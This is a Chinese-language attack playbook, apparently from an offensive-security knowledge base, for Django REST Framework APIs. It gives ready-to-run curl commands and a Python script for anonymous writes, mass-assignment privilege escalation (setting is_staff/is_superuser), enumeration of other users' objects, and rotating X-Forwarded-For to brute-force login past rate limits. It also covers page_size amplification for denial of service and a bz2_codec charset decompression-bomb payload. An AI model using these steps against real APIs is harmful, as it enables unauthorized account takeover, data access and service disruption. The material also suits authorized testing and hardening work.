---
title: Django REST Framework 缺陷面
categories: ["web"]
topics: ["drf", "django", "serializer", "throttle", "api"]
signals: ["browsable api 页面", "?format=json", "AllowAny 默认权限", "page_size 参数", "Accept: text/html 返回 HTML"]
load_when: "目标是 DRF 驱动的 API；出现 Browsable API 页面、?format= 后缀、DRF 风格分页字段、序列化器批量赋值嫌疑或需要绕限流时加载"
---

> **适用版本**：DRF 3.12–3.18.x（默认值与源码以 master 为准）、django-filter 2.x/24.x、Django 3.2/4.2/5.x
> **最后更新**：2026-12-06
> **覆盖**：`ModelSerializer` 批量赋值、Browsable API 与 `?format=`、默认可达权限、认证与 CSRF、限流桶绕过、过滤器注入、分页与响应膨胀
> **参考**：DRF 源码与文档、OSV/GHSA 记录，见文末「参考来源」

**目录**

- 识别与 Triage
- 核心知识点
- 攻击链与解题流程
- 常见变体与绕过
- 工具与脚本模板
- 易错点与验证
- 进阶方向
- 参考来源

## 识别与 Triage

DRF 的指纹非常稳定：分页字段是 `count`/`next`/`previous`/`results`；错误体是字段名到数组的映射（`{"username": ["This field is required."]}`）；`?format=json` 与 `?format=api` 都认；`Accept: text/html` 会返回 Browsable API 的 HTML 页面（内含所有可写字段的表单）。

第一信号清单：GET 任意集合端点返回 `results` 数组；带 `?format=api` 返回 HTML 渲染器页面；OPTIONS 响应含 `Allow` 与表单元数据；401 响应头带 `WWW-Authenticate: Basic realm="api"`（`BasicAuthentication` 默认启用）；`settings.REST_FRAMEWORK` 未设时权限默认 `AllowAny`。

```bash
# 渲染器与格式后缀
curl -s 'https://t.example.com/api/users/?format=api' | grep -Eo 'Browsable API|csrfmiddlewaretoken|name="[a-z_]+"' | sort -u | head
curl -s -H 'Accept: text/html' -o /dev/null -w 'html:%{http_code}\n' 'https://t.example.com/api/users/'
curl -s -o /dev/null -w 'json:%{http_code}\n' 'https://t.example.com/api/users/?format=json'
# 匿名可达性（默认 AllowAny）
curl -s -o /dev/null -w 'anon:%{http_code} %{size_download}\n' 'https://t.example.com/api/users/'
# 分页参数是否可被客户端放大
for q in '' '?page_size=1000' '?limit=1000' '?page=1'; do
  printf '%-16s ' "$q"; curl -s "https://t.example.com/api/users/$q" | head -c 120; echo; done
# 限流桶绕过：换 X-Forwarded-For
curl -s -o /dev/null -w 'a:%{http_code}\n' -H 'X-Forwarded-For: 1.1.1.1' 'https://t.example.com/api/login/'
curl -s -o /dev/null -w 'b:%{http_code}\n' -H 'X-Forwarded-For: 2.2.2.2' 'https://t.example.com/api/login/'
```

「现象→推断」：

| 现象 | 推断 |
| --- | --- |
| `?format=api` 返回 HTML 表单 | Browsable API 未关，字段名/可选值全暴露 |
| 匿名 GET 列表 200 | `DEFAULT_PERMISSION_CLASSES` 仍为 `AllowAny` |
| 401 带 `Basic realm="api"` | 默认认证含 `BasicAuthentication`，可试弱口令 |
| `?page_size=1000` 生效 | 配了 `page_size_query_param` 且没设 `max_page_size` |
| 换 XFF 后 429 消失 | 限流以客户端可控 IP 为桶键 |
| `?ordering=-password` 有排序效果 | `ordering_fields` 放开或回退到全字段 |
| 列表里出现未在文档中的字段 | `fields='__all__'` 或 `SerializerMethodField` 泄露内部字段 |

## 核心知识点

### 默认可达：`AllowAny` 与默认渲染器

`rest_framework/settings.py` 的 `DEFAULTS` 决定「什么都不配」时的行为，这是审计的起点：

| 设置项 | 默认值 | 安全含义 |
| --- | --- | --- |
| `DEFAULT_PERMISSION_CLASSES` | `['rest_framework.permissions.AllowAny']` | 未显式配置即全站匿名可读可写 |
| `DEFAULT_AUTHENTICATION_CLASSES` | `SessionAuthentication`, `BasicAuthentication` | 会话认证需 CSRF；Basic 可暴力破解 |
| `DEFAULT_RENDERER_CLASSES` | `JSONRenderer`, `BrowsableAPIRenderer` | 生产环境常把 Browsable 留在线上 |
| `DEFAULT_THROTTLE_CLASSES` | `[]` | 默认不限流 |
| `DEFAULT_THROTTLE_RATES` | `{'user': None, 'anon': None}` | 配了类但没配速率 = 不限 |
| `NUM_PROXIES` | `None` | 限流 ident 直接用 `X-Forwarded-For` |
| `PAGE_SIZE` / `DEFAULT_PAGINATION_CLASS` | `None` | 不分页 = 一次返回全表 |
| `URL_FORMAT_OVERRIDE` | `'format'` | `?format=` 可覆盖 Accept 头 |
| `SEARCH_PARAM` / `ORDERING_PARAM` | `'search'` / `'ordering'` | 过滤参数名固定，易探测 |
| `HTML_SELECT_CUTOFF` | `1000` | Browsable API 外键下拉最多渲染 1000 项 |

### `ModelSerializer` 的批量赋值面

`fields = '__all__'` 把模型全部字段（含 `is_staff`、`is_superuser`、`balance`）暴露为可写；`read_only_fields` 写错名字（拼错、写成 `read_only` 元组位置错）则静默不生效；`extra_kwargs = {'password': {'write_only': True}}` 只影响输出不影响写入。`HiddenField(default=...)` 让字段不出现在输入里但总会写值（典型是 `owner`/`tenant`），`default=CurrentUserDefault()` 在匿名时可能落到 `None`。`SerializerMethodField` 是只读的，但它取什么由 `get_<name>` 决定 —— 里面 `obj.password`、`obj.api_key`、`obj.user.email` 就是响应里的字段泄露。

### 关系字段枚举与越权

`PrimaryKeyRelatedField(queryset=Model.objects.all())` 在响应里给出主键，在请求里接受任意存在的 pk：既是**枚举**（遍历 pk 拿别人对象）也是**越权**（写入他表外键）。`SlugRelatedField(slug_field='email')` 更糟——直接把邮箱当标识符回显。序列化器若没有 `validate_<field>`，`POST /api/orders/ {"user": 12345}` 就能替别人下单。`StringRelatedField`/`HyperlinkedRelatedField` 会带出 `__str__` 与 URL。

### `?format=` 与 Browsable API

`format_suffix_patterns(urlpatterns, suffix_required=False, allowed=None)` 给每条路由追加 `r'\.(?P<format>[a-z0-9]+)/?$'`（给了 `allowed` 时收窄为 `(json|api)`），再配合 `URL_FORMAT_OVERRIDE='format'` 的 query 形式。两者都只做「选渲染器」：`?format=api` 强行走 `BrowsableAPIRenderer`，`?format=json` 强制 JSON。**这个正则是字符类，不存在回溯爆炸**；真实价值是绕过只针对 `Accept` 头的 WAF/网关规则，以及用 HTML 渲染器拿到表单字段清单与 `csrfmiddlewaretoken`。`suffix_required=True` 时无后缀 URL 直接 404，不同前缀的报错差异可用于路径枚举。

### 认证：Token 不过期，Session 要 CSRF

`TokenAuthentication` 的 `Token` 只有 `created`，没有 `expires`——泄露即永久有效，退出登录也不吊销（`authtoken_token` 里一行删掉才算）。`SessionAuthentication` 复用 Django session，DRF 对不安全方法强制 CSRF 校验（`enforce_csrf`），所以「DRF 接口没有 CSRF」是常见误判；反过来，`BasicAuthentication` 与 `TokenAuthentication` 不走 CSRF，适合做越权测试。

### 限流桶与 `NUM_PROXIES`

`SimpleRateThrottle.get_ident` 在 `NUM_PROXIES is None`（默认）时把 `X-Forwarded-For` 与 `REMOTE_ADDR` 直接拼成 ident；设为整数时取「从右数第 N 个」地址。于是默认配置下客户端换一个 XFF 就换一个桶，`429` 变 `200`；只有 `NUM_PROXIES` 正确配置且前置代理会覆写 XFF 时桶才稳定。`AnonRateThrottle` 用同一 ident，`UserRateThrottle` 用 `request.user.pk`。

### 过滤器与排序的注入面

`DjangoFilterBackend` 的 `filterset_fields` 决定可过滤字段与算子（`{'username': ['exact', 'contains']}`）；写成 `'__all__'` 或含关系路径（`'user__is_staff'`）就能跨表推断。`SearchFilter` 的 `search_fields` 前缀与 Django admin 同源：`^` startswith、`=` exact、`$` iregex、`@` 全文（仅 Postgres）。`OrderingFilter` 的 `?ordering=` 校验 `ordering_fields`，未设置时**回退到序列化器可读字段**，`'__all__'` 则放开全字段（含关系路径）——非法字段被静默丢弃，所以「没报错」不等于「没生效」。

分页要点：`PageNumberPagination` 的 `page_size_query_param` 默认 `None`，客户端传 `?page_size=` **无效**；一旦设了它却没设 `max_page_size`，`?page_size=100000` 就是一次全表序列化 + N+1 查询。

### 两条近年真实 CVE

| 编号 | 组件与区间 | 机制 |
| --- | --- | --- |
| CVE-2026-73228（GHSA-2m8g-3cmr-wg3w） | DRF < 3.17.2 | `request.data` 绕过 Django `DATA_UPLOAD_MAX_MEMORY_SIZE`：解析器把原始 `HttpRequest` 当流，`read()` 不触发 `_check_data_too_big()`，超大 JSON 直接进内存 |
| CVE-2026-114136（GHSA-3547-9m27-7rxg） | DRF < 3.18.2 | `JSONParser` 用 `Content-Type` 里的 charset 当 codec：`charset=bz2_codec` 把请求流包进解压器，108 字节 body 解出 5000 万字符，放大 46 万倍 |

两条的共同教训：**解析器信任了请求头里的元数据**。验证版本后再打，别对已修版本空放 payload。

## 攻击链与解题流程

### Step 1：确认 DRF 与渲染器状态

目的：确认是 DRF、拿到可写字段清单、判断 Browsable API 是否在线上。

```bash
curl -s -D - -o /dev/null 'https://t.example.com/api/users/' | grep -Ei 'allow:|vary:|www-authenticate'
curl -s 'https://t.example.com/api/users/?format=api' | grep -Eo '<option value="[^"]*"|name="[a-z_]+"' | sort -u | head -30
curl -s -X OPTIONS -D - -o /dev/null 'https://t.example.com/api/users/' | grep -Ei 'allow'
```

失败分支：

- `?format=api` 404：`format_suffix_patterns` 未启用，改 `Accept: text/html`。
- HTML 页面 403 而 JSON 200：渲染器被按权限裁剪，直接走 JSON 探测。
- OPTIONS 405：`APIView` 关掉了 `options`，改用 `HEAD`/`GET` 推字段。

### Step 2：找无需凭证的读写能力

目的：验证 `AllowAny` 默认值是否在线上，以及写操作是否真的需要认证。

```bash
for m in GET POST PUT PATCH DELETE; do
  printf '%-7s ' "$m"; curl -s -o /dev/null -X "$m" -w '%{http_code}\n' 'https://t.example.com/api/users/'; done
curl -s -X POST 'https://t.example.com/api/users/' -H 'Content-Type: application/json' -d '{}' | head -c 300; echo
curl -s -X POST 'https://t.example.com/api/users/' -H 'Content-Type: application/json' \
  -d '{"username":"probe1","password":"x","is_staff":true}'
```

失败分支：

- 全 401：认证生效，转 Step 3 拿低权账号。
- POST 400 且报错列出字段：拿字段清单做批量赋值，直接下一步。
- POST 405：只读视图集，找 `/api/users/{id}/` 与自定义 action。

### Step 3：批量赋值与关系越权

目的：用 `fields='__all__'` 与关系字段把低权账号抬成高权，或读写他人数据。

```bash
# 自抬权
curl -s -X PATCH 'https://t.example.com/api/users/me/' -H 'Content-Type: application/json' \
  -H 'Authorization: Token <low>' -d '{"is_staff":true,"is_superuser":true}'
# 篡改他人对象（pk 枚举）
for id in 1 2 3; do curl -s -o /dev/null -w "$id:%{http_code}\n" \
  -H 'Authorization: Token <low>' "https://t.example.com/api/orders/$id/"; done
# 关系字段写入他人
curl -s -X POST 'https://t.example.com/api/orders/' -H 'Content-Type: application/json' \
  -H 'Authorization: Token <low>' -d '{"user":1,"amount":1}'
```

失败分支：

- 200 但字段没变：有 `validate_*` 或 `read_only` 真的生效，改试 `PUT` 全量或 `?format=json` 之外的路径。
- 403/400 提示字段只读：换成自定义 action 或嵌套写（`profile.role`）。
- 关系字段 400：`queryset` 被收窄（`.filter(owner=request.user)`），改试越权读。

### Step 4：绕限流与放大响应

目的：在登录/枚举接口上突破速率限制，或用分页参数把响应放大到 DoS 级别。

```bash
for i in $(seq 1 30); do
  curl -s -o /dev/null -w '%{http_code} ' -X POST 'https://t.example.com/api/login/' \
    -H 'Content-Type: application/json' -H "X-Forwarded-For: 10.0.0.$i" -d '{"username":"a","password":"b"}'
done; echo
curl -s -o /dev/null -w 'big:%{http_code} %{size_download} %{time_total}\n' 'https://t.example.com/api/users/?page_size=100000'
```

失败分支：

- 一直 429：`NUM_PROXIES` 配置正确或用了 Redis 全局桶，放弃限流绕过。
- `page_size` 被忽略：`page_size_query_param` 未启用，改试 `?limit=`/`?per_page=`。
- 429 但响应体含 `Retry-After`：说明是自定义限流器，读它的键（IP/UA/cookie）。

### Step 5：解析器层与信息泄露收尾

目的：确认版本是否落在 CVE 区间，并从错误体、Schema 端点、调试端点收割剩余信息。

```bash
curl -s -o /dev/null -w 'charset:%{http_code} %{size_download}\n' -X POST 'https://t.example.com/api/users/' \
  -H 'Content-Type: application/json; charset=bz2_codec' --data-binary 'x'
for p in /api/schema/ /api/docs/ /api/redoc/ /api/auth/ /api/users/1/; do
  printf '%-16s ' "$p"; curl -s -o /dev/null -w '%{http_code} %{size_download}\n' "https://t.example.com$p"; done
curl -s 'https://t.example.com/api/users/999999/' | head -c 200; echo
```

失败分支：

- `bz2_codec` 直接 400/415：`codecs._is_text_encoding` 校验已修（≥3.18.2），停手。
- schema 端点 404：未装 drf-spectacular，改从 Browsable API 拿字段。

## 常见变体与绕过

| 变体 | 触发条件 | 要点 |
| --- | --- | --- |
| `fields = '__all__'` 提权 | 序列化器未收窄字段 | `is_staff`/`is_superuser`/`balance` 可直接写 |
| `read_only_fields` 拼错 | 字段名与模型不一致 | 拼错静默失效，响应里能写就说明没生效 |
| `HiddenField(default=...)` | 字段不出现在输入 | 值仍被写入，用于 `owner`/`tenant` 时可伪造归属 |
| `SerializerMethodField` 泄露 | `get_x` 读内部属性 | `password`/`api_key`/`email` 随列表吐出 |
| `PrimaryKeyRelatedField` 枚举 | `queryset=Model.objects.all()` | 遍历 pk 取他人对象，写入即越权 |
| `SlugRelatedField(slug_field=...)` | 用邮箱/手机号做标识 | 直接把敏感标识符回显在响应里 |
| `?format=api` 强制 HTML | `URL_FORMAT_OVERRIDE='format'` | 绕过只查 `Accept` 头的网关，拿表单字段 |
| `Accept: text/html` | Browsable 渲染器未关 | 同 `?format=api`，且带 `csrfmiddlewaretoken` |
| `TokenAuthentication` 永不过期 | 默认 Token 实现 | 泄露的 token 长期有效，登出不吊销 |
| `page_size` 放大 | 配了 `page_size_query_param` 无 `max_page_size` | 一次全表序列化，N+1 放大成 DoS |
| `ordering='__all__'` | `OrderingFilter` 放开字段 | 关系路径可排序，推断关联表字段 |
| `filterset_fields` 跨表 | 含 `user__is_staff` 等路径 | 用过滤结果差异推断他人属性 |

## 工具与脚本模板

依赖与版本：

| 工具 | 版本 | 用途 | 备注 |
| --- | --- | --- | --- |
| Python | 3.9+ | 跑字段枚举脚本 | 只用标准库 |
| requests | 2.31+ | 带会话/Token 的批量测试 | 需处理 CSRF 时用 `Session` |
| drf-spectacular | 0.27+ | 生成/比对 schema（若目标有） | 仅用于比对字段，不要真装进目标 |
| curl | 7.68+ | 方法与格式后缀对比 | `-X` 全方法扫可达性 |

脚本：从 Browsable API 的表单与 400 报错体反推可写字段，并逐字段试写。

```python
#!/usr/bin/env python3
"""drf_fields.py — 枚举 DRF 可写字段并试写。用法: python drf_fields.py <collection_url> [token]"""
import json, re, sys, urllib.error, urllib.request

URL = sys.argv[1]
TOKEN = sys.argv[2] if len(sys.argv) > 2 else None

def call(method="GET", body=None, accept="application/json"):
    data = json.dumps(body).encode() if body is not None else None
    req = urllib.request.Request(URL, data=data, method=method)
    req.add_header("Accept", accept)
    req.add_header("Content-Type", "application/json")
    if TOKEN:
        req.add_header("Authorization", f"Token {TOKEN}")
    try:
        with urllib.request.urlopen(req, timeout=15) as r:
            return r.status, r.read().decode("utf-8", "replace")
    except urllib.error.HTTPError as e:
        return e.code, e.read().decode("utf-8", "replace")
    except Exception as e:
        return -1, str(e)

html = call(accept="text/html")[1]
fields = sorted(set(re.findall(r'name="([a-z_][a-z0-9_]*)"', html)))
print(f"[i] form fields: {fields}")

status, body = call("POST", {})
try:
    err = json.loads(body)
    declared = list(err.keys()) if isinstance(err, dict) else []
    print(f"[i] POST {status} declared: {declared}")
except Exception:
    declared = []
    print(f"[i] POST {status} body: {body[:160]}")

for name in sorted(set(fields) | set(declared)):
    probe = {name: "1", "username": "probe", "password": "x"}
    status, _ = call("POST", probe)
    print(f"    {name:22} -> {status}")
```

## 易错点与验证

| 易错点 | 症状 | 验证方法 |
| --- | --- | --- |
| 认为 DRF 一定没有 CSRF | 直接 POST 会话接口被 403 | `SessionAuthentication` 强制 CSRF，先取 `csrftoken` |
| 把 `?format=` 当 ReDoS | 发超长 `format` 值毫无延迟 | 现版本是 `[a-z0-9]+` 字符类；改用渲染器/IP 泄露面 |
| 以为 `?page_size=` 总有效 | 传 100000 仍返回默认页大小 | `page_size_query_param` 默认 `None`，需先确认已启用 |
| 拿 400 当字段不存在 | 报错里有字段但试写 400 | 400 常是校验失败（必填缺失），看 `non_field_errors` |
| 认为 `SerializerMethodField` 可写 | POST 该字段被忽略 | 它只读，改从响应里读它泄露的值 |
| 用 `X-Forwarded-For` 一定绕开限流 | 换了 XFF 仍 429 | 需 `NUM_PROXIES=None` 且桶用 IP；看 Flask/网关是否覆写 |
| 把 Browsable 403 当 API 关闭 | HTML 403 就放弃 | `Accept: application/json` 可能仍 200 |
| 认为 token 会过期 | 隔天用旧 token 仍成功 | DRF 默认无过期；按 `Token` 表判断是否有效 |
| 对已修版本放 CVE payload | `charset=bz2_codec` 得到 415 | 先指纹 DRF 版本，≥3.18.2 已修 |
| 把 OPTIONS 405 当不可探 | 拿不到 `Allow` 就以为没接口 | 用 `GET`/`HEAD` 与 400 报错体推字段 |

## 进阶方向

- **ViewSet 与 action 审计**：`@action(detail=True)` 常忘记挂权限类，`permission_classes` 在 action 上覆盖后与列表页不一致。
- **`get_serializer_class()` 分支**：按 `request.method` 返回不同序列化器时，读用 `ReadSerializer`、写用 `ModelSerializer`，写路径常漏字段裁剪。
- **嵌套写的校验缺口**：`create()` 里手工 `Model.objects.create(**validated_data)`，嵌套 dict 未过子序列化器校验。
- **限流与缓存后端**：`DEFAULT_THROTTLE_CLASSES` 配了但缓存是 `LocMemCache`，多进程下桶不共享，实际速率是配置值 × worker 数。

## 参考来源

- DRF 文档：settings 默认值（`DEFAULT_PERMISSION_CLASSES`、`NUM_PROXIES`、`PAGE_SIZE`、`URL_FORMAT_OVERRIDE`）—— https://www.django-rest-framework.org/api-guide/settings/ （访问于 2026-12-06）
- DRF 源码 `rest_framework/settings.py`（`DEFAULTS` 全表）—— https://github.com/encode/django-rest-framework/blob/master/rest_framework/settings.py （访问于 2026-12-06）
- DRF 源码 `rest_framework/routers.py`（`SimpleRouter`/`DefaultRouter` 路由与 `lookup_value_regex`）—— https://github.com/encode/django-rest-framework/blob/master/rest_framework/routers.py （访问于 2026-12-06）
- DRF 源码 `rest_framework/urlpatterns.py`（`format_suffix_patterns` 的 `format` 正则）—— https://github.com/encode/django-rest-framework/blob/master/rest_framework/urlpatterns.py （访问于 2026-12-06）
- CVE-2026-73228：`request.data` 绕过 `DATA_UPLOAD_MAX_MEMORY_SIZE`，修复 3.17.2 —— https://github.com/advisories/GHSA-2m8g-3cmr-wg3w （访问于 2026-12-06）
- CVE-2026-114136：`JSONParser` 按 `Content-Type` charset 选 codec 导致解压炸弹，修复 3.18.2 —— https://github.com/advisories/GHSA-3547-9m27-7rxg （访问于 2026-12-06）
- DRF 文档：throttling（`NUM_PROXIES` 与 `get_ident` 语义）—— https://www.django-rest-framework.org/api-guide/throttling/ （访问于 2026-12-06）
